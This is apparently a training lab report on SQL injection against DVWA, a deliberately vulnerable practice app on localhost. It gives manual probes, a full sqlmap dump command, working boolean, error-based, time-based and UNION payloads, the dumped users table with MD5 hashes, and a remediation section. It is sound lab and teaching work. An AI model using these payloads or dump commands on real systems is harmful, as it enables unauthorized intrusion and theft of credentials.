# Week 1 Day 5: SQL Injection — Detection & Exploitation Report (`sqli_report.md`)

- **Target:** DVWA `http://127.0.0.1:8081/vulnerabilities/sqli/` (Security Level: `low`)
- **OWASP Category:** `A03:2021 — Injection` (`WSTG-INPV-05`)

---

## 1. Manual Testing Evidence
1. **Single-Quote Probe (`?id=1'&Submit=Submit`):**  
   Triggered a live SQL syntax error (`sqli_manual_error_triggered: true`), confirming unsanitized string interpolation into the MySQL/MariaDB query.
2. **Boolean Bypass (`?id=' OR '1'='1&Submit=Submit`):**  
   Returned all 5 user records directly in the HTTP response:
   - `admin admin`
   - `Gordon Brown`
   - `Hack Me`
   - `Pablo Picasso`
   - `Bob Smith`

---

## 2. Automated Exploitation (`sqlmap`)
**Command Executed:**
```bash
sqlmap -u "http://127.0.0.1:8081/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=low" --batch \
  -D dvwa -T users -C user_id,first_name,last_name,user,password --dump
```

**Confirmed Injection Vectors (146 HTTP requests):**
- **Boolean-based blind:** `id=1' OR NOT 5924=5924#`
- **Error-based (`EXTRACTVALUE`):** `id=1' AND EXTRACTVALUE(3351,CONCAT(0x5c,0x716a6b6b71,(SELECT (ELT(3351=3351,1))),0x7176707071))-- qFMq`
- **Time-based blind (`SLEEP`):** `id=1' AND (SELECT 8477 FROM (SELECT(SLEEP(5)))DyJq)-- NeBL`
- **UNION query (2 columns):** `id=1' UNION ALL SELECT NULL,CONCAT(...)#`

**Extracted Database Table (`dvwa.users` — 5 rows):**

| `user_id` | `user` | `first_name` | `last_name` | `password` (MD5 Hash) |
|---|---|---|---|---|
| `1` | `admin` | `admin` | `admin` | `5f4dcc3b5aa765d61d8327deb882cf99` |
| `2` | `gordonb` | `Gordon` | `Brown` | `e99a18c428cb38d5f260853678922e03` |
| `3` | `1337` | `Hack` | `Me` | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| `4` | `pablo` | `Pablo` | `Picasso` | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| `5` | `smithy` | `Bob` | `Smith` | `5f4dcc3b5aa765d61d8327deb882cf99` |

---

## 3. Remediation
Replace string concatenation with parameterized prepared statements (`PDO` / `mysqli_prepare`), disable verbose database error display in production, and hash passwords with `password_hash()` (Argon2id/bcrypt) instead of unsalted MD5.
